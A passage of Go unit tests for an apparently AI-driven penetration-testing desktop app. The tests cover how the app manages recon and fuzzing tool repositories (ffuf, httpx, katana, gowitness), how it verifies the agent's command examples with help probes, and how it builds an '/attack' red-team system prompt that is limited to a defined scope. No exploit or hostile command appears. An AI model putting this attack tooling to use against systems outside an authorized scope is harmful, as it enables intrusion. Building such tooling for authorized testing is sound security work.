	repo := normalizeToolRepository(ToolRepository{
		ID:         "builtin-ffuf",
		Name:       "ffuf",
		Repository: "https://github.com/ffuf/ffuf.git",
		Enabled:    true,
		Installed:  true,
		BuiltIn:    true,
	}, home)
	app.settings = app.withResolvedDefaults(AppSettings{
		Provider:         api.ProviderOpenAI,
		Model:            "mimo-v2.5-pro",
		Cwd:              tmp,
		ToolRepositories: []ToolRepository{repo},
	})
	if err := os.MkdirAll(repo.RepositoryPath, 0755); err != nil {
		t.Fatalf("mkdir repository cache: %v", err)
	}
	writeToolRepositorySkillForTest(t, repo)

	if err := app.RemoveToolRepository(repo.ID); err != nil {
		t.Fatalf("RemoveToolRepository() error = %v", err)
	}
	var found *ToolRepository
	for i := range app.settings.ToolRepositories {
		if app.settings.ToolRepositories[i].ID == repo.ID {
			found = &app.settings.ToolRepositories[i]
			break
		}
	}
	if found == nil {
		t.Fatal("built-in repository was removed from settings")
	}
	if found.Enabled || !found.Installed {
		t.Fatalf("built-in repo = %#v, want disabled with cached skill", *found)
	}
	if _, err := os.Stat(repo.LocalPath); !os.IsNotExist(err) {
		t.Fatalf("skill dir still exists or stat failed: %v", err)
	}
	if !toolRepositoryCachedSkillExists(home, repo) {
		t.Fatal("built-in skill cache was not preserved")
	}
	if _, err := os.Stat(repo.RepositoryPath); err != nil {
		t.Fatalf("repository cache should remain for built-in repo: %v", err)
	}
}

func TestSetToolRepositoryEnabledMovesSkillWithoutRerunningAgent(t *testing.T) {
	tmp := t.TempDir()
	app := newTestService(t)
	home := app.layout.Home
	repo := normalizeToolRepository(ToolRepository{
		ID:         "builtin-gowitness",
		Name:       "gowitness",
		Repository: "https://github.com/sensepost/gowitness.git",
		Enabled:    true,
		Installed:  true,
		BuiltIn:    true,
	}, home)
	app.settings = app.withResolvedDefaults(AppSettings{
		Provider:         api.ProviderOpenAI,
		Model:            "mimo-v2.5-pro",
		Cwd:              tmp,
		ToolRepositories: []ToolRepository{repo},
	})
	writeToolRepositorySkillForTest(t, repo)
	runnerCalls := 0
	app.toolRepositoryRunner = func(ctx context.Context, repo ToolRepository, mode string) error {
		runnerCalls++
		return fmt.Errorf("runner should not be called")
	}

	disabled, err := app.SetToolRepositoryEnabled(repo.ID, false)
	if err != nil {
		t.Fatalf("SetToolRepositoryEnabled(false) error = %v", err)
	}
	if disabled.Enabled || !disabled.Installed {
		t.Fatalf("disabled repo = %#v, want disabled but cached installed", disabled)
	}
	if toolRepositorySkillExists(home, repo) {
		t.Fatal("disabled skill is still discoverable")
	}
	if !toolRepositoryCachedSkillExists(home, repo) {
		t.Fatal("disabled skill cache was not preserved")
	}

	enabled, err := app.SetToolRepositoryEnabled(repo.ID, true)
	if err != nil {
		t.Fatalf("SetToolRepositoryEnabled(true) error = %v", err)
	}
	if !enabled.Enabled || !enabled.Installed || enabled.Error != "" {
		t.Fatalf("enabled repo = %#v, want restored installed repo", enabled)
	}
	if !toolRepositorySkillExists(home, repo) {
		t.Fatal("re-enabled skill was not restored")
	}
	if runnerCalls != 0 {
		t.Fatalf("runnerCalls = %d, want 0", runnerCalls)
	}
}

func TestRefreshToolRepositoryFailureKeepsExistingSkillInstalled(t *testing.T) {
	tmp := t.TempDir()
	app := newTestService(t)
	home := app.layout.Home
	repo := normalizeToolRepository(ToolRepository{
		ID:         "builtin-httpx",
		Name:       "HTTPX",
		Repository: "https://github.com/projectdiscovery/httpx.git",
		Enabled:    true,
		Installed:  true,
		BuiltIn:    true,
	}, home)
	app.settings = app.withResolvedDefaults(AppSettings{
		Provider:         api.ProviderOpenAI,
		Model:            "mimo-v2.5-pro",
		Cwd:              tmp,
		ToolRepositories: []ToolRepository{repo},
	})
	events := make(chan ToolRepositoryProgressEvent, 8)
	app.SetEventSink(EventSink{
		EmitToolRepositoryProgress: func(event ToolRepositoryProgressEvent) {
			events <- event
		},
	})
	writeToolRepositorySkillForTest(t, repo)
	app.toolRepositoryRunner = func(ctx context.Context, repo ToolRepository, mode string) error {
		return fmt.Errorf("generated SKILL.md is missing")
	}

	refreshed, err := app.RefreshToolRepository(repo.ID)
	if err != nil {
		t.Fatalf("RefreshToolRepository() error = %v", err)
	}
	if !refreshed.Installed {
		t.Fatalf("refreshed repo = %#v, want existing skill still installed", refreshed)
	}
	event := waitForToolRepositoryEvent(t, events, func(event ToolRepositoryProgressEvent) bool {
		return event.ID == repo.ID && event.Phase == "error"
	})
	if event.Repository == nil || !event.Repository.Installed || !strings.Contains(event.Repository.Error, "generated SKILL.md is missing") {
		t.Fatalf("error event = %#v, want installed repo with refresh error", event)
	}
	if !toolRepositorySkillExists(home, repo) {
		t.Fatal("existing skill disappeared after failed refresh")
	}
}

func TestRefreshToolRepositoryRemovesIncompleteSkillButKeepsRepositoryCache(t *testing.T) {
	tmp := t.TempDir()
	app := newTestService(t)
	home := app.layout.Home
	repo := normalizeToolRepository(ToolRepository{
		ID:         "builtin-gowitness",
		Name:       "gowitness",
		Repository: "https://github.com/sensepost/gowitness.git",
		Enabled:    true,
		Installed:  false,
		BuiltIn:    true,
	}, home)
	app.settings = app.withResolvedDefaults(AppSettings{
		Provider:         api.ProviderOpenAI,
		Model:            "mimo-v2.5-pro",
		Cwd:              tmp,
		ToolRepositories: []ToolRepository{repo},
	})
	if err := os.MkdirAll(repo.LocalPath, 0755); err != nil {
		t.Fatalf("mkdir incomplete skill: %v", err)
	}
	if err := os.MkdirAll(repo.RepositoryPath, 0755); err != nil {
		t.Fatalf("mkdir repository cache: %v", err)
	}
	app.toolRepositoryRunner = func(ctx context.Context, repo ToolRepository, mode string) error {
		if _, err := os.Stat(repo.LocalPath); !os.IsNotExist(err) {
			t.Fatalf("incomplete skill dir still exists or stat failed: %v", err)
		}
		if _, err := os.Stat(repo.RepositoryPath); err != nil {
			t.Fatalf("repository cache was removed: %v", err)
		}
		writeToolRepositorySkillForTest(t, repo)
		return nil
	}

	if _, err := app.RefreshToolRepository(repo.ID); err != nil {
		t.Fatalf("RefreshToolRepository() error = %v", err)
	}
	deadline := time.After(2 * time.Second)
	for {
		if toolRepositorySkillExists(home, repo) {
			return
		}
		select {
		case <-deadline:
			t.Fatal("timed out waiting for regenerated skill")
		case <-time.After(10 * time.Millisecond):
		}
	}
}

func TestToolRepositoryAgentPromptIncludesContract(t *testing.T) {
	tmp := t.TempDir()
	home := t.TempDir()
	repo := normalizeToolRepository(ToolRepository{
		ID:         "builtin-ffuf",
		Name:       "ffuf",
		Repository: "https://github.com/ffuf/ffuf.git",
	}, home)
	prompt := toolRepositoryAgentPrompt(tmp, home, repo, "refresh")
	for _, want := range []string{
		"Repository URL or path: https://github.com/ffuf/ffuf.git",
		"Repository cache path: " + repo.RepositoryPath,
		"Skill directory: " + repo.LocalPath,
		"Installation policy: try to install or verify",
		"Validate discovery",
		"Skill name: autopentest-builtin-ffuf",
		"{{TOOL_REPOSITORY_DIR}}",
		"verify every concrete command example",
		"check the exact installed version's help output",
		"detect command-name collisions",
		"harmless parser probe",
		"in its own tool call",
		"same absolute path",
		"Prove repository identity",
		"go version -m",
	} {
		if !strings.Contains(prompt, want) {
			t.Fatalf("prompt missing %q:\n%s", want, prompt)
		}
	}
}

func TestToolRepositoryCommandVerificationRequiresSuccessfulRuntimeEvidence(t *testing.T) {
	var verification toolRepositoryCommandVerification
	for _, event := range []query.ToolCallEvent{
		{
			ToolName:  constants.ToolBash,
			ToolInput: `{"command":"type -a httpx"}`,
			Output:    "httpx is /Users/example/go/bin/httpx",
		},
		{
			ToolName:  constants.ToolBash,
			ToolInput: `{"command":"/Users/example/go/bin/httpx -version"}`,
			Output:    "projectdiscovery.io httpx version v1.9.0",
		},
		{
			ToolName:  constants.ToolBash,
			ToolInput: `{"command":"/Users/example/go/bin/httpx -sc -h"}`,
			Output:    "httpx help: -sc status-code",
		},
	} {
		verification.Observe(event, "httpx")
	}
	if err := verification.Validate("httpx"); err != nil {
		t.Fatalf("Validate() error = %v", err)
	}
}

func TestToolRepositoryCommandVerificationRejectsMissingOrFailedEvidence(t *testing.T) {
	var verification toolRepositoryCommandVerification
	verification.Observe(query.ToolCallEvent{
		ToolName:  constants.ToolBash,
		ToolInput: `{"command":"type -a katana"}`,
		Output:    "katana is /Users/example/go/bin/katana",
	}, "katana")
	verification.Observe(query.ToolCallEvent{
		ToolName:  constants.ToolBash,
		ToolInput: `{"command":"/Users/example/go/bin/katana -version"}`,
		Output:    "katana version v1.2.3",
	}, "katana")
	verification.Observe(query.ToolCallEvent{
		ToolName:  constants.ToolBash,
		ToolInput: `{"command":"/Users/example/go/bin/katana -kf robotstxt -h"}`,
		Output:    "katana help",
		Error:     "command failed",
	}, "katana")

	err := verification.Validate("katana")
	if err == nil || !strings.Contains(err.Error(), "parser probe") {
		t.Fatalf("Validate() error = %v, want missing parser probe", err)
	}
}

func TestToolRepositoryCommandVerificationAcceptsPowerShellResolution(t *testing.T) {
	var verification toolRepositoryCommandVerification
	for _, event := range []query.ToolCallEvent{
		{
			ToolName:  constants.ToolPowerShell,
			ToolInput: `{"command":"Get-Command ffuf"}`,
			Output:    "/Users/example/bin/ffuf",
		},
		{
			ToolName:  constants.ToolPowerShell,
			ToolInput: `{"command":"/Users/example/bin/ffuf -V"}`,
			Output:    "ffuf version 2.1.0",
		},
		{
			ToolName:  constants.ToolPowerShell,
			ToolInput: `{"command":"/Users/example/bin/ffuf -ac -h"}`,
			Output:    "ffuf help: -ac auto-calibrate",
		},
	} {
		verification.Observe(event, "ffuf")
	}
	if err := verification.Validate("ffuf"); err != nil {
		t.Fatalf("Validate() error = %v", err)
	}
}

func TestToolRepositoryCommandVerificationRequiresRepositoryIdentityEvidence(t *testing.T) {
	repo := ToolRepository{
		Name:           "HTTPX",
		Repository:     "https://github.com/projectdiscovery/httpx.git",
		RepositoryPath: "/Users/example/repos/httpx",
	}
	var verification toolRepositoryCommandVerification
	for _, event := range []query.ToolCallEvent{
		{
			ToolName:  constants.ToolBash,
			ToolInput: `{"command":"type -a httpx"}`,
			Output:    "httpx is /Users/example/go/bin/httpx",
		},
		{
			ToolName:  constants.ToolBash,
			ToolInput: `{"command":"/Users/example/go/bin/httpx -version"}`,
			Output:    "projectdiscovery.io httpx version v1.9.0",
		},
		{
			ToolName:  constants.ToolBash,
			ToolInput: `{"command":"/Users/example/go/bin/httpx -sc -h"}`,
			Output:    "httpx help",
		},
	} {
		verification.Observe(event, "httpx")
	}
	if err := verification.ValidateRepositoryIdentity(repo, "httpx"); err == nil {
		t.Fatal("ValidateRepositoryIdentity() accepted version output without repository identity")
	}

	verification.Observe(query.ToolCallEvent{
		ToolName:  constants.ToolBash,
		ToolInput: `{"command":"go version -m /Users/example/go/bin/httpx"}`,
		Output:    "path github.com/projectdiscovery/httpx/cmd/httpx",
	}, "httpx")
	if err := verification.ValidateRepositoryIdentity(repo, "httpx"); err != nil {
		t.Fatalf("ValidateRepositoryIdentity() error = %v", err)
	}
}

func TestToolRepositoryCommandVerificationRejectsChainedFalsePositive(t *testing.T) {
	var verification toolRepositoryCommandVerification
	verification.Observe(query.ToolCallEvent{
		ToolName: constants.ToolBash,
		ToolInput: `{"command":"type -a katana; /missing/katana -version; ` +
			`/missing/katana -kf robotstxt -h; true"}`,
		Output: "katana is /missing/katana",
	}, "katana")

	if err := verification.Validate("katana"); err == nil {
		t.Fatal("Validate() accepted evidence from a chained command with only the final segment succeeding")
	}
}

func TestToolRepositoryCommandVerificationChecksEverySkillExample(t *testing.T) {
	skillPath := filepath.Join(t.TempDir(), "SKILL.md")
	content := `---
name: autopentest-builtin-httpx
description: Probe HTTP services
---

` + "```bash" + `
httpx -u <target> -sc
httpx -u <target> -sc -title
` + "```" + `
`
	if err := os.WriteFile(skillPath, []byte(content), 0o644); err != nil {
		t.Fatalf("WriteFile() error = %v", err)
	}

	var verification toolRepositoryCommandVerification
	verification.Observe(query.ToolCallEvent{
		ToolName:  constants.ToolBash,
		ToolInput: `{"command":"/Users/example/go/bin/httpx -u https://example.com -sc -h"}`,
		Output:    "httpx help: -u target, -sc status-code",
	}, "httpx")
	if err := verification.ValidateSkillExamples(skillPath, "httpx"); err == nil ||
		!strings.Contains(err.Error(), "-title") {
		t.Fatalf("ValidateSkillExamples() error = %v, want missing title example", err)
	}

	verification.Observe(query.ToolCallEvent{
		ToolName:  constants.ToolBash,
		ToolInput: `{"command":"/Users/example/go/bin/httpx -u https://example.com -sc -title -h"}`,
		Output:    "httpx help: -u target, -sc status-code, -title page title",
	}, "httpx")
	if err := verification.ValidateSkillExamples(skillPath, "httpx"); err != nil {
		t.Fatalf("ValidateSkillExamples() error = %v", err)
	}
}

func TestToolRepositoryCommandVerificationPreservesRepeatedEnumArguments(t *testing.T) {
	skillPath := filepath.Join(t.TempDir(), "SKILL.md")
	content := `---
name: autopentest-builtin-katana
description: Crawl web applications
---

` + "```bash" + `
katana -u <target> -kf robotstxt -kf sitemapxml
` + "```" + `
`
	if err := os.WriteFile(skillPath, []byte(content), 0o644); err != nil {
		t.Fatalf("WriteFile() error = %v", err)
	}

	var verification toolRepositoryCommandVerification
	verification.Observe(query.ToolCallEvent{
		ToolName:  constants.ToolBash,
		ToolInput: `{"command":"/Users/example/go/bin/katana -u https://example.com -kf robotstxt,sitemapxml -h"}`,
		Output:    "katana help: -u target, -kf known-files",
	}, "katana")
	if err := verification.ValidateSkillExamples(skillPath, "katana"); err == nil {
		t.Fatal("ValidateSkillExamples() accepted comma-separated values for a repeated enum example")
	}

	verification.Observe(query.ToolCallEvent{
		ToolName:  constants.ToolBash,
		ToolInput: `{"command":"/Users/example/go/bin/katana -u https://example.com -kf robotstxt -kf sitemapxml -h"}`,
		Output:    "katana help: -u target, -kf known-files",
	}, "katana")
	if err := verification.ValidateSkillExamples(skillPath, "katana"); err != nil {
		t.Fatalf("ValidateSkillExamples() error = %v", err)
	}
}

func TestToolRepositoryCommandVerificationDoesNotReuseOneProbeForDistinctExamples(t *testing.T) {
	skillPath := filepath.Join(t.TempDir(), "SKILL.md")
	content := `---
name: autopentest-builtin-httpx
description: Probe HTTP services
---

` + "```bash" + `
httpx -u <target> -sc
httpx -u https://example.com -sc
` + "```" + `
`
	if err := os.WriteFile(skillPath, []byte(content), 0o644); err != nil {
		t.Fatalf("WriteFile() error = %v", err)
	}

	var verification toolRepositoryCommandVerification
	probe := query.ToolCallEvent{
		ToolName:  constants.ToolBash,
		ToolInput: `{"command":"/Users/example/go/bin/httpx -u https://example.com -sc -h"}`,
		Output:    "httpx help: -u target, -sc status-code",
	}
	verification.Observe(probe, "httpx")
	if err := verification.ValidateSkillExamples(skillPath, "httpx"); err == nil {
		t.Fatal("ValidateSkillExamples() reused one probe for two distinct examples")
	}

	verification.Observe(probe, "httpx")
	if err := verification.ValidateSkillExamples(skillPath, "httpx"); err != nil {
		t.Fatalf("ValidateSkillExamples() error = %v", err)
	}
}

func TestToolRepositoryCommandVerificationRejectsUnfencedCommandExamples(t *testing.T) {
	skillPath := filepath.Join(t.TempDir(), "SKILL.md")
	content := `---
name: autopentest-builtin-httpx
description: Probe HTTP services
---

` + "```bash" + `
httpx -u <target> -sc
` + "```" + `

Do not copy this stale inline example: ` + "`httpx https://target`" + `.
`
	if err := os.WriteFile(skillPath, []byte(content), 0o644); err != nil {
		t.Fatalf("WriteFile() error = %v", err)
	}

	var verification toolRepositoryCommandVerification
	verification.Observe(query.ToolCallEvent{
		ToolName:  constants.ToolBash,
		ToolInput: `{"command":"/Users/example/go/bin/httpx -u https://example.com -sc -h"}`,
		Output:    "httpx help: -u target, -sc status-code",
	}, "httpx")
	err := verification.ValidateSkillExamples(skillPath, "httpx")
	if err == nil || !strings.Contains(err.Error(), "outside a language-labelled shell fence") {
		t.Fatalf("ValidateSkillExamples() error = %v, want unfenced command rejection", err)
	}
}

func TestToolRepositoryCommandVerificationRequiresHelpToListExampleFlags(t *testing.T) {
	skillPath := filepath.Join(t.TempDir(), "SKILL.md")
	content := `---
name: autopentest-builtin-httpx
description: Probe HTTP services
---

` + "```bash" + `
httpx -u <target> -bad-flag
` + "```" + `
`
	if err := os.WriteFile(skillPath, []byte(content), 0o644); err != nil {
		t.Fatalf("WriteFile() error = %v", err)
	}

	var verification toolRepositoryCommandVerification
	verification.Observe(query.ToolCallEvent{
		ToolName:  constants.ToolBash,
		ToolInput: `{"command":"/Users/example/go/bin/httpx -u https://example.com -bad-flag -h"}`,
		Output:    "httpx help: -u target",
	}, "httpx")
	err := verification.ValidateSkillExamples(skillPath, "httpx")
	if err == nil || !strings.Contains(err.Error(), "-bad-flag") {
		t.Fatalf("ValidateSkillExamples() error = %v, want flag missing from help output", err)
	}
}

func TestParseDesktopPromptMode(t *testing.T) {
	tests := []struct {
		name       string
		prompt     string
		wantMode   string
		wantPrompt string
	}{
		{
			name:       "attack command",
			prompt:     "/attack 梳理登录接口攻击面",
			wantMode:   "attack",
			wantPrompt: "梳理登录接口攻击面",
		},
		{
			name:       "analysis default",
			prompt:     "分析最近的错误日志",
			wantMode:   "analysis",
			wantPrompt: "分析最近的错误日志",
		},
		{
			name:       "unknown command stays in prompt",
			prompt:     "/unknown keep literal",
			wantMode:   "analysis",
			wantPrompt: "/unknown keep literal",
		},
		{
			name:     "empty command asks for context",
			prompt:   "/audit",
			wantMode: "audit",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			mode, gotPrompt := parseDesktopPromptMode(tt.prompt)
			if mode.Name != tt.wantMode {
				t.Fatalf("mode = %q, want %q", mode.Name, tt.wantMode)
			}
			if tt.wantPrompt != "" && gotPrompt != tt.wantPrompt {
				t.Fatalf("prompt = %q, want %q", gotPrompt, tt.wantPrompt)
			}
			if strings.TrimSpace(gotPrompt) == "" {
				t.Fatal("prompt is empty")
			}
		})
	}
}

func TestDesktopSystemPromptIncludesWorkflow(t *testing.T) {
	mode, _ := parseDesktopPromptMode("/attack check scope")
	got := desktopSystemPrompt(AppSettings{Cwd: "/tmp/project"}, mode)
	if !strings.Contains(got, "Current working directory: /tmp/project") {
		t.Fatalf("system prompt missing cwd: %s", got)
	}
	if !strings.Contains(got, "Active workflow: 攻击面验证") {
		t.Fatalf("system prompt missing workflow: %s", got)
	}
	if !strings.Contains(got, "red-team / penetration-testing planner") {
		t.Fatalf("system prompt missing attack instructions: %s", got)
	}
	if !strings.Contains(got, "explicitly defined target and engagement scope") {
		t.Fatalf("system prompt missing attack scope boundary: %s", got)
	}
	if !strings.Contains(got, "controlled proof-of-concept validation") {
		t.Fatalf("system prompt missing controlled validation guidance: %s", got)
	}
}

func TestDesktopSystemPromptIncludesCommandFailureRecovery(t *testing.T) {
	got := desktopSystemPrompt(AppSettings{Cwd: "/tmp/project"}, desktopPromptModes()["analysis"])
	if !strings.Contains(got, constants.CommandExecutionGuidance) {
		t.Fatalf("system prompt does not contain shared command execution guidance: %s", got)
	}
	for _, want := range []string{
		"read its stdout/stderr diagnostics",
		"never repeat the identical failing call",
		"Prefer short, single-purpose commands",
		"do not redirect stderr to /dev/null",
		"verify its identity and version",
		"use byte limits such as head -c",
	} {
		if !strings.Contains(got, want) {
			t.Fatalf("system prompt missing command recovery guidance %q: %s", want, got)
		}
	}
}

func TestDesktopSystemPromptIncludesManagedScratchpad(t *testing.T) {
	app := newTestService(t)
	got := app.desktopSystemPrompt(AppSettings{Cwd: "/tmp/project"}, desktopPromptModes()["analysis"])
	scratchpad := filepath.Join(app.layout.Home, "scratchpad")
	if !strings.Contains(got, scratchpad) {
		t.Fatalf("system prompt missing managed scratchpad %q: %s", scratchpad, got)
	}
	if !strings.Contains(got, "instead of /tmp") {
		t.Fatalf("system prompt missing /tmp replacement guidance: %s", got)
	}
}

func TestDesktopSystemPromptIncludesPlanAndGoalRuntimeGuidance(t *testing.T) {
	app := newTestService(t)
	app.goalManager.SetText("tests pass")
	if _, err := app.SetPlanModeEnabled(true); err != nil {
		t.Fatalf("SetPlanModeEnabled error = %v", err)
	}

	mode, _ := parseDesktopPromptMode("/attack check scope")
	got := app.desktopSystemPrompt(AppSettings{Cwd: "/tmp/project"}, mode)
	for _, want := range []string{
		"# Plan Mode",
		"Use TodoWrite to maintain the planning checklist",
		"call ExitPlanMode with a user-visible plan_summary",
		"# Goal Mode",
		"Active goal: tests pass",
		"loop-engineering contract",
	} {
		if !strings.Contains(got, want) {
			t.Fatalf("system prompt missing %q: %s", want, got)
		}
	}
}

func TestBackgroundAgentCompletionInjectsMessageAndQueuesInternalResume(t *testing.T) {
	tmp := t.TempDir()
	app := newTestService(t)
	app.memory = newMemoryServiceForTest(t, tmp)
	started := make(chan struct{}, 1)
	release := make(chan struct{})
	app.streamRunner = func(ctx context.Context, sessionID, turnID, prompt string, attachments []ChatAttachment) (*ChatMessage, error) {
		started <- struct{}{}
		select {
		case <-release:
			if app.consumeInternalTurn(turnID) {
				_ = app.drainPendingInjectedMessages(sessionID)
			}
			return &ChatMessage{Type: "result", Role: "system", Content: "continued", Timestamp: time.Now().UnixMilli()}, nil
		case <-ctx.Done():
			return nil, ctx.Err()
		}
	}
	session, err := app.StartSession()
	if err != nil {
		t.Fatalf("StartSession() error = %v", err)
	}

	app.registerBackgroundAgentToolUse(session.ID, "turn-user", "agent-tu", "task-1", "background review")
	app.handleBackgroundAgentNotification(tasks.TaskNotification{
		TaskID:      "task-1",
		Description: "background review",
		Status:      string(types.TaskStatusCompleted),
		ToolUseID:   "agent-tu",
		Result:      "found evidence in internal/services/auth.go:42",
		Timestamp:   time.Now(),
	})
	select {
	case <-started:
	case <-time.After(2 * time.Second):
		t.Fatal("timed out waiting for internal resume turn")
	}

	loaded, err := app.OpenSession(session.ID)
	if err != nil {
		t.Fatalf("OpenSession() error = %v", err)
	}
	foundUI := false
	for _, message := range loaded.Messages {
		if message.Type == "tool" && message.ToolUseID == "agent-tu" && strings.Contains(message.Content, "found evidence") {
			foundUI = true
			break
		}
	}
	if !foundUI {
		t.Fatalf("session messages missing injected background result: %#v", loaded.Messages)
	}

	app.mu.Lock()
	stream := app.streams[session.ID]
	pendingCount := len(app.pendingInjectedMessages[session.ID])
	app.mu.Unlock()
	if stream == nil || !stream.running {
		t.Fatalf("stream = %#v, want running internal resume turn", stream)
	}
	if pendingCount == 0 {
		t.Fatal("pending injected messages were not queued for internal resume")
	}

	close(release)
	deadline := time.After(2 * time.Second)
	for {
		app.mu.Lock()
		running := app.streams[session.ID] != nil
		app.mu.Unlock()
		if !running {
			return
		}
		select {
		case <-deadline:
			t.Fatal("timed out waiting for internal resume turn to finish")
		case <-time.After(10 * time.Millisecond):
		}
	}
}
